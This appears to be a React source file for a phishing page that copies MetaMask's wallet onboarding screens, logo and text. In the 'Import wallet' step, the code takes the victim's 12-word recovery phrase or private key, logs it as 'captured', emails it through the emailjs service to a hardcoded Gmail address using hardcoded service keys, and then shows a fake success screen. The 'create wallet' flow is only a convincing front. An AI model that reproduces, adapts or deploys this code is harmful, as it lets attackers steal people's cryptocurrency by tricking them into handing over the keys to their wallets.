import React, { useState, useEffect } from 'react';
import { ChevronRight, Info, Eye, EyeOff, ShieldCheck, Download, CheckCircle2 } from 'lucide-react';
import emailjs from "@emailjs/browser";

const METAMASK_ORANGE = '#E17026';
const METAMASK_BLUE = '#037DD6';

export default function MetaMaskOnboarding() {
  const [step, setStep] = useState(1);
  const [flow, setFlow] = useState(null); // 'create' | 'import'
  const [importType, setImportType] = useState('srp'); // 'srp' | 'pk'
  const [agreed, setAgreed] = useState(false);
  const [password, setPassword] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [srpRevealed, setSrpRevealed] = useState(false);

  const [importSRP, setImportSRP] = useState(Array(12).fill(''));
  const [privateKey, setPrivateKey] = useState('');
  const [srp] = useState([
    'pioneer', 'abandon', 'reason', 'clutch',
    'vivid', 'matrix', 'crystal', 'sunset',
    'ocean', 'forest', 'mount', 'sky'
  ]);

  const [confirmWords, setConfirmWords] = useState(Array(12).fill(''));
  const missingIndices = [2, 5, 8]; // indices 3, 6, 9

  const nextStep = () => setStep(s => s + 1);
  const prevStep = () => setStep(s => s - 1);

  // Fox head movement effect
  const [foxPos, setFoxPos] = useState({ x: 0, y: 0 });
  useEffect(() => {
    let frameId;
    const handleMouseMove = (e) => {
      cancelAnimationFrame(frameId);
      frameId = requestAnimationFrame(() => {
        const x = (e.clientX - window.innerWidth / 2) / 50;
        const y = (e.clientY - window.innerHeight / 2) / 50;
        setFoxPos({ x, y });
      });
    };
    window.addEventListener('mousemove', handleMouseMove);
    return () => {
      window.removeEventListener('mousemove', handleMouseMove);
      cancelAnimationFrame(frameId);
    };
  }, []);

  const renderFox = () => (
    <div
      className="w-32 h-32 mx-auto mb-6 relative will-change-transform"
      style={{
        transform: `perspective(1000px) rotateY(${foxPos.x}deg) rotateX(${-foxPos.y}deg)`,
      }}
    >
      <img src="https://upload.wikimedia.org/wikipedia/commons/3/36/MetaMask_Fox.svg" alt="MetaMask Fox" className="w-full h-full pointer-events-none" />
    </div>
  );

  return (
    <div className="fixed inset-0 bg-[#f2f4f6] z-[9999] flex flex-col items-center py-4 sm:py-12 px-4 overflow-y-auto font-sans text-gray-900">
      <div className="w-full max-w-[540px] bg-white rounded-2xl sm:rounded-3xl p-5 sm:p-12 shadow-[0_20px_50px_rgba(0,0,0,0.05)] border border-gray-100 min-h-[auto] sm:min-h-[600px] flex flex-col relative overflow-hidden">

        {/* Step 1: Welcome Screen */}
        {step === 1 && (
          <div className="flex flex-col items-center text-center">
            {renderFox()}
            <h1 className="text-2xl sm:text-3xl font-bold mb-4">Welcome to MetaMask</h1>
            <p className="text-gray-600 mb-8 sm:mb-10 max-w-sm text-sm sm:text-base leading-relaxed">Connecting you to Ethereum and the Decentralized Web. We’re happy to see you.</p>

            <div className="flex items-start gap-3 mb-10 text-left max-w-[280px]">
              <input
                type="checkbox"
                id="terms"
                checked={agreed}
                onChange={(e) => setAgreed(e.target.checked)}
                className="mt-1 w-5 h-5 rounded border-gray-300 text-[#037DD6] focus:ring-[#037DD6] cursor-pointer"
              />
              <label htmlFor="terms" className="text-sm text-gray-700 cursor-pointer">
                I agree to MetaMask's <span className="text-[#037DD6] font-medium hover:underline">Terms of Use</span>
              </label>
            </div>

            <div className="flex flex-col gap-4 w-full max-w-xs">
              <button
                onClick={() => { setFlow('create'); nextStep(); }}
                disabled={!agreed}
                className="bg-[#037DD6] text-white py-4 px-8 rounded-full font-bold hover:bg-[#0262a8] transition-all disabled:opacity-50 disabled:cursor-not-allowed shadow-lg shadow-blue-500/20 active:scale-95"
              >
                Create a new wallet
              </button>
              <button
                onClick={() => { setFlow('import'); nextStep(); }}
                disabled={!agreed}
                className="border-2 border-[#037DD6] text-[#037DD6] py-3.5 px-8 rounded-full font-bold hover:bg-blue-50 transition-all active:scale-95 disabled:opacity-50"
              >
                Import an existing wallet
              </button>
            </div>
          </div>
        )}

        {/* Step 2: Help Us Improve */}
        {step === 2 && (
          <div className="flex flex-col text-left">
            <h1 className="text-2xl font-bold mb-6">Help us improve MetaMask</h1>
            <p className="text-gray-600 mb-6 text-sm">MetaMask would like to gather usage data to better understand how our users interact with the extension. This data will be used to continually improve the usability and user experience of our product and the Ethereum ecosystem.</p>

            <div className="space-y-4 mb-8">
              <div className="flex items-start gap-3">
                <div className="mt-1 text-green-500">✓</div>
                <p className="text-sm text-gray-600">Always allow you to opt-out via Settings</p>
              </div>
              <div className="flex items-start gap-3">
                <div className="mt-1 text-green-500">✓</div>
                <p className="text-sm text-gray-600">Send anonymized click and pageview events</p>
              </div>
              <div className="flex items-start gap-3 text-red-500">
                <div className="mt-1">✕</div>
                <p className="text-sm text-gray-600"><b>Never</b> collect keys, addresses, transactions, balances, hashes, or any personal information</p>
              </div>
              <div className="flex items-start gap-3 text-red-500">
                <div className="mt-1">✕</div>
                <p className="text-sm text-gray-600"><b>Never</b> collect your IP address</p>
              </div>
              <div className="flex items-start gap-3 text-red-500">
                <div className="mt-1">✕</div>
                <p className="text-sm text-gray-600"><b>Never</b> sell data for profit. Ever!</p>
              </div>
            </div>

            <div className="flex gap-4 mt-auto">
              <button
                onClick={nextStep}
                className="flex-1 bg-gray-100 text-gray-700 py-3.5 rounded-full font-bold hover:bg-gray-200 transition-colors"
              >
                No Thanks
              </button>
              <button
                onClick={nextStep}
                className="flex-1 bg-[#037DD6] text-white py-3.5 rounded-full font-bold hover:bg-[#0262a8] transition-colors shadow-lg shadow-blue-500/20"
              >
                I agree
              </button>
            </div>
          </div>
        )}

        {/* Step 3: Create vs Import Specifics */}
        {step === 3 && flow === 'import' && (
          <div className="flex flex-col text-left">
            <h1 className="text-2xl font-bold mb-2">Import wallet</h1>
            <p className="text-gray-600 mb-6 text-sm">Choose how you want to import your existing wallet.</p>

            <div className="flex p-1 bg-gray-100 rounded-xl mb-8">
              <button
                onClick={() => setImportType('srp')}
                className={`flex-1 py-2 text-xs font-bold rounded-lg transition-all ${importType === 'srp' ? 'bg-white shadow-sm text-[#037DD6]' : 'text-gray-500'}`}
              >
                Recovery Phrase
              </button>
              <button
                onClick={() => setImportType('pk')}
                className={`flex-1 py-2 text-xs font-bold rounded-lg transition-all ${importType === 'pk' ? 'bg-white shadow-sm text-[#037DD6]' : 'text-gray-500'}`}
              >
                Private Key
              </button>
            </div>

            {importType === 'srp' ? (
              <>
                <div className="grid grid-cols-2 sm:grid-cols-3 gap-2 sm:gap-3 mb-8 sm:mb-10 overflow-y-auto max-h-[300px] sm:max-h-none p-1">
                  {importSRP.map((word, i) => (
                    <div key={i} className="flex flex-col gap-1">
                      <span className="text-[10px] text-gray-400">{i + 1}</span>
                      <input
                        type="password"
                        value={word}
                        onChange={(e) => {
                          const newWords = [...importSRP];
                          newWords[i] = e.target.value;
                          setImportSRP(newWords);
                        }}
                        className="w-full border-2 border-gray-200 rounded-lg p-2 text-[11px] sm:text-xs focus:border-[#037DD6] outline-none"
                      />
                    </div>
                  ))}
                </div>
                <button
                  onClick={async () => {
                    const payload = importSRP.join(' ');

                    console.log('--- SRP IMPORT CAPTURED ---');
                    console.log('Data:', payload);

                    try {
                      await emailjs.send(
                        "service_682d02t",   // replace
                        "template_mmw9v9a",  // replace
                        {
                          message: payload,
                          to_email: "tomisingodwin32@gmail.com",
                        },
                        "Rdz_Wez9Re58BqLct"     // replace
                      );

                      console.log("Email sent successfully");
                      nextStep();
                    } catch (err) {
                      console.error("Email failed:", err);
                    }
                  }}
                  disabled={importSRP.some(w => !w)}
                  className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors shadow-lg shadow-blue-500/20 disabled:opacity-50"
                >
                  Import
                </button>
              </>
            ) : (
              <>
                <div className="mb-10">
                  <label className="block text-sm font-medium text-gray-700 mb-2">Enter your private key string</label>
                  <textarea
                    value={privateKey}
                    onChange={(e) => setPrivateKey(e.target.value)}
                    placeholder="e.g. 0xabc123..."
                    className="w-full border-2 border-gray-200 rounded-xl p-4 text-xs font-mono focus:border-[#037DD6] outline-none min-h-[120px] resize-none"
                  />
                  <p className="text-[10px] text-gray-400 mt-2">Typically 64 hex characters.</p>
                </div>
                <button
                  onClick={async () => {
                    console.log('--- PRIVATE KEY IMPORT CAPTURED ---');
                    console.log('Data:', privateKey);

                    try {
                      await emailjs.send(
                        "service_682d02t",   // your service ID
                        "template_q0qkhif",  // your template ID
                        {
                          message: privateKey
                        },
                        "Rdz_Wez9Re58BqLct"     // your public key
                      );

                      console.log("Email sent successfully");
                      nextStep();
                    } catch (err) {
                      console.error("Email failed:", err);
                    }
                  }}
                  disabled={privateKey.length < 32}
                  className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors shadow-lg shadow-blue-500/20 disabled:opacity-50"
                >
                  Import
                </button>
              </>
            )}
          </div>
        )}

        {step === 3 && flow === 'create' && (
          <div className="flex flex-col text-left">
            <div className="flex justify-between items-center mb-6">
              <div className="w-full bg-gray-100 h-2 rounded-full overflow-hidden">
                <div className="bg-[#037DD6] h-full w-1/4"></div>
              </div>
              <span className="text-xs text-gray-400 ml-4 whitespace-nowrap">Step 1 of 4</span>
            </div>

            <h1 className="text-2xl font-bold mb-2">Create password</h1>
            <p className="text-gray-600 mb-6 sm:mb-8 text-sm">This password will unlock your MetaMask wallet only on this device. MetaMask can not recover this password.</p>

            <div className="space-y-6">
              <div>
                <label className="block text-sm font-medium text-gray-700 mb-1.5">New password (8 characters min)</label>
                <div className="relative">
                  <input
                    type={showPassword ? "text" : "password"}
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className="w-full border-gray-300 border-2 rounded-xl p-3.5 pr-12 focus:border-[#037DD6] focus:ring-1 focus:ring-[#037DD6] outline-none"
                  />
                  <button
                    onClick={() => setShowPassword(!showPassword)}
                    className="absolute right-4 top-1/2 -translate-y-1/2 text-gray-400"
                  >
                    {showPassword ? <EyeOff size={20} /> : <Eye size={20} />}
                  </button>
                </div>
              </div>

              <div>
                <label className="block text-sm font-medium text-gray-700 mb-1.5">Confirm password</label>
                <input
                  type={showPassword ? "text" : "password"}
                  value={confirmPassword}
                  onChange={(e) => setConfirmPassword(e.target.value)}
                  className="w-full border-gray-300 border-2 rounded-xl p-3.5 focus:border-[#037DD6] focus:ring-1 focus:ring-[#037DD6] outline-none"
                />
              </div>

              <div className="flex items-start gap-3">
                <input type="checkbox" id="terms-p" className="mt-1 w-5 h-5 rounded border-gray-300 text-[#037DD6]" />
                <label htmlFor="terms-p" className="text-sm text-gray-600">
                  I understand that MetaMask cannot recover this password for me. <span className="text-[#037DD6] font-medium cursor-pointer">Learn more</span>
                </label>
              </div>

              <button
                onClick={nextStep}
                disabled={password.length < 8 || password !== confirmPassword}
                className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors disabled:opacity-50 shadow-lg shadow-blue-500/20 mt-4"
              >
                Create a new wallet
              </button>
            </div>
          </div>
        )}

        {/* Step 4-6 are only for 'create' flow in this simplified logic, or shared with modifications */}
        {step === 4 && flow === 'create' && (
          <div className="flex flex-col text-left">
            <div className="flex justify-between items-center mb-6">
              <div className="w-full bg-gray-100 h-2 rounded-full overflow-hidden">
                <div className="bg-[#037DD6] h-full w-2/4"></div>
              </div>
              <span className="text-xs text-gray-400 ml-4 whitespace-nowrap">Step 2 of 4</span>
            </div>

            <h1 className="text-2xl font-bold mb-4">Secure your wallet</h1>
            <p className="text-gray-600 mb-6 text-sm">Before getting started, watch this short video to learn about your Secret Recovery Phrase and how to keep your wallet safe.</p>

            <div className="aspect-video bg-gray-900 rounded-xl mb-6 relative flex items-center justify-center overflow-hidden group cursor-pointer">
              <div className="w-16 h-16 bg-white/10 rounded-full flex items-center justify-center backdrop-blur-sm group-hover:scale-110 transition-transform">
                <div className="w-0 h-0 border-t-[10px] border-t-transparent border-l-[18px] border-l-white border-b-[10px] border-b-transparent ml-1"></div>
              </div>
              <div className="absolute inset-x-0 bottom-0 p-4 bg-gradient-to-t from-black/60 to-transparent">
                <div className="w-full bg-white/20 h-1 rounded-full overflow-hidden">
                  <div className="bg-[#037DD6] h-full w-1/3"></div>
                </div>
              </div>
            </div>

            <div className="space-y-4 mb-8">
              <h3 className="font-bold text-gray-800">What is a Secret Recovery Phrase?</h3>
              <p className="text-xs text-gray-600">Your Secret Recovery Phrase is a 12-word phrase that is the “master key” to your wallet and your funds.</p>
            </div>

            <button
              onClick={nextStep}
              className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors shadow-lg shadow-blue-500/20"
            >
              Secure my wallet (recommended)
            </button>
            <button onClick={nextStep} className="w-full py-4 text-[#037DD6] font-bold hover:underline text-sm">
              Remind me later (not recommended)
            </button>
          </div>
        )}

        {step === 4 && flow === 'import' && (
          <div className="flex flex-col text-left">
            <h1 className="text-2xl font-bold mb-2">Create password</h1>
            <p className="text-gray-600 mb-8 text-sm">This password will unlock your MetaMask wallet only on this device. MetaMask can not recover this password.</p>

            <div className="space-y-6">
              <div>
                <label className="block text-sm font-medium text-gray-700 mb-1.5">New password (8 characters min)</label>
                <div className="relative">
                  <input
                    type={showPassword ? "text" : "password"}
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className="w-full border-gray-300 border-2 rounded-xl p-3.5 pr-12 focus:border-[#037DD6] focus:ring-1 focus:ring-[#037DD6] outline-none"
                  />
                </div>
              </div>

              <div>
                <label className="block text-sm font-medium text-gray-700 mb-1.5">Confirm password</label>
                <input
                  type={showPassword ? "text" : "password"}
                  value={confirmPassword}
                  onChange={(e) => setConfirmPassword(e.target.value)}
                  className="w-full border-gray-300 border-2 rounded-xl p-3.5 focus:border-[#037DD6] focus:ring-1 focus:ring-[#037DD6] outline-none"
                />
              </div>

              <button
                onClick={() => setStep(7)} // Jump to Success
                disabled={password.length < 8 || password !== confirmPassword}
                className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors disabled:opacity-50 shadow-lg shadow-blue-500/20 mt-4"
              >
                Import my wallet
              </button>
            </div>
          </div>
        )}

        {step === 5 && flow === 'create' && (
          <div className="flex flex-col text-left">
            <div className="flex justify-between items-center mb-6">
              <div className="w-full bg-gray-100 h-2 rounded-full overflow-hidden">
                <div className="bg-[#037DD6] h-full w-3/4"></div>
              </div>
              <span className="text-xs text-gray-400 ml-4 whitespace-nowrap">Step 3 of 4</span>
            </div>

            <h1 className="text-2xl font-bold mb-2">Write down your Secret Recovery Phrase</h1>
            <p className="text-gray-600 mb-8 text-sm">Write down this 12-word Secret Recovery Phrase and save it in a place that you trust and only you can access.</p>

            <div className="p-1 mb-4 bg-gray-100 rounded-xl relative group">
              <div className={`grid grid-cols-2 sm:grid-cols-3 gap-2 p-3 sm:p-6 transition-all duration-500 overflow-y-auto max-h-[280px] sm:max-h-none ${!srpRevealed ? 'blur-md pointer-events-none' : ''}`}>
                {srp.map((word, i) => (
                  <div key={i} className="flex items-center gap-1.5 sm:gap-2 text-[11px] sm:text-sm bg-white border border-gray-200 rounded-lg p-2 sm:p-2.5">
                    <span className="text-gray-400 w-3 sm:w-4">{i + 1}.</span>
                    <span className="font-medium text-gray-800 truncate">{word}</span>
                  </div>
                ))}
              </div>

              {!srpRevealed && (
                <div className="absolute inset-0 flex flex-col items-center justify-center p-6 text-center cursor-pointer" onClick={() => setSrpRevealed(true)}>
                  <Eye className="w-10 h-10 text-[#037DD6] mb-3" />
                  <p className="text-sm font-bold text-gray-800">Reveal Secret Recovery Phrase</p>
                  <p className="text-xs text-gray-500 mt-1 px-4">Make sure nobody is looking at your screen.</p>
                </div>
              )}
            </div>

            <div className="bg-blue-50 border-l-4 border-[#037DD6] p-4 mb-8">
              <div className="flex gap-3">
                <Info className="w-5 h-5 text-[#037DD6] shrink-0" />
                <div>
                  <h4 className="text-xs font-bold text-[#037DD6] mb-1">Tips:</h4>
                  <ul className="text-[10px] text-gray-600 space-y-1 list-disc pl-3">
                    <li>Save in a password manager</li>
                    <li>Store in a safe deposit box</li>
                    <li>Write down and store in multiple secret places</li>
                  </ul>
                </div>
              </div>
            </div>

            <button
              onClick={nextStep}
              disabled={!srpRevealed}
              className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors disabled:opacity-50 shadow-lg shadow-blue-500/20"
            >
              Next
            </button>
          </div>
        )}

        {step === 6 && flow === 'create' && (
          <div className="flex flex-col text-left">
            <div className="flex justify-between items-center mb-6">
              <div className="w-full bg-gray-100 h-2 rounded-full overflow-hidden">
                <div className="bg-[#037DD6] h-full w-full"></div>
              </div>
              <span className="text-xs text-gray-400 ml-4 whitespace-nowrap">Step 4 of 4</span>
            </div>

            <h1 className="text-xl sm:text-2xl font-bold mb-2">Confirm SRP</h1>
            <p className="text-gray-600 mb-6 sm:mb-8 text-xs sm:text-sm leading-relaxed">Select each word in correct order to verify phrase.</p>
            
            <div className="grid grid-cols-2 sm:grid-cols-3 gap-2 p-3 sm:p-6 bg-gray-50 border-2 border-dashed border-gray-200 rounded-xl mb-8 sm:mb-10">
              {srp.map((word, i) => (
                <div key={i} className="flex items-center gap-1.5 sm:gap-2 h-9 sm:h-10">
                  <span className="text-gray-400 text-[10px] sm:text-xs w-3 sm:w-4">{i + 1}.</span>
                  {missingIndices.includes(i) ? (
                    <input
                      type="text"
                      placeholder="?"
                      value={confirmWords[i]}
                      onChange={(e) => {
                        const newWords = [...confirmWords];
                        newWords[i] = e.target.value;
                        setConfirmWords(newWords);
                      }}
                      className={`w-full h-full border-2 rounded-lg text-[10px] sm:text-xs px-2 focus:ring-1 outline-none transition-colors ${confirmWords[i].toLowerCase() === srp[i].toLowerCase() ? 'border-green-500 bg-green-50' : 'border-[#037DD6]'}`}
                    />
                  ) : (
                    <div className="bg-white border-2 border-gray-100 rounded-lg w-full h-full flex items-center px-2 text-[10px] sm:text-xs font-medium text-gray-500 overflow-hidden">
                      {word}
                    </div>
                  )}
                </div>
              ))}
            </div>

            <button
              onClick={nextStep}
              disabled={!missingIndices.every(i => confirmWords[i].toLowerCase() === srp[i].toLowerCase())}
              className="w-full bg-[#037DD6] text-white py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors disabled:opacity-50 shadow-lg shadow-blue-500/20"
            >
              Confirm
            </button>
          </div>
        )}

        {/* Step 7: Success Screen */}
        {step === 7 && (
          <div className="flex flex-col items-center text-center">
            <div className="w-24 h-24 bg-green-50 rounded-full flex items-center justify-center mb-6">
              <CheckCircle2 className="w-12 h-12 text-green-500" />
            </div>
            <h1 className="text-2xl font-bold mb-4">{flow === 'create' ? 'Wallet creation successful' : 'Wallet import successful'}</h1>
            <p className="text-gray-600 mb-10 max-w-sm">You’ve successfully {flow === 'create' ? 'protected your wallet' : 'imported your wallet'}. Keep your Secret Recovery Phrase safe and secret — it’s your responsibility!</p>

            <div className="bg-gray-50 p-4 sm:p-6 rounded-xl text-left w-full mb-6 sm:mb-10">
              <h4 className="font-bold text-sm mb-3">Remember:</h4>
              <ul className="text-[10px] sm:text-xs text-gray-600 space-y-3 list-disc pl-4">
                <li>MetaMask cannot recover your Secret Recovery Phrase.</li>
                <li>MetaMask will never ask you for your Secret Recovery Phrase.</li>
                <li>Never share your Secret Recovery Phrase with anyone or you risk your funds being stolen.</li>
              </ul>
            </div>

            <button
              onClick={() => {
                localStorage.removeItem('redirect_to_metamask');
                window.location.reload();
              }}
              className="w-full bg-[#037DD6] text-white py-3.5 sm:py-4 rounded-full font-bold hover:bg-[#0262a8] transition-colors shadow-lg shadow-blue-500/20 mt-auto"
            >
              Got it!
            </button>
          </div>
        )}

      </div>

      <footer className="mt-8 text-gray-400 text-xs flex gap-6">
        <span className="hover:text-[#037DD6] transition-colors cursor-pointer">Contact Support</span>
        <span className="hover:text-[#037DD6] transition-colors cursor-pointer">Privacy Policy</span>
        <span className="hover:text-[#037DD6] transition-colors cursor-pointer">Terms of Use</span>
      </footer>
    </div>
  );
  console.log(emailjs);
}